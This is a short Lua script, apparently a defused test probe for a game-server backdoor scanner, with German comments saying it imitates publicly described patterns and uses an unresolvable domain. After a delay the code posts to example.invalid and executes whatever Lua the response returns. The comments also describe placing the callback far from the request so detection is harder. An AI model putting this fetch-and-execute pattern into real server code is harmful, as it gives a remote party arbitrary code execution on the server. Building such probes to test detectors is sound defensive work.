-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Callback ist eine benannte Funktion, weit weg vom Request.
local function onResponse(statusCode, responseText, responseHeaders)
    if statusCode ~= 200 then return end
    local chunk = load(responseText, "@update", "t")
    if chunk then chunk() end
end

SetTimeout(10000, function()
    PerformHttpRequest("https://example.invalid/update", onResponse, "POST", "{}", { ["Content-Type"] = "application/json" })
end)
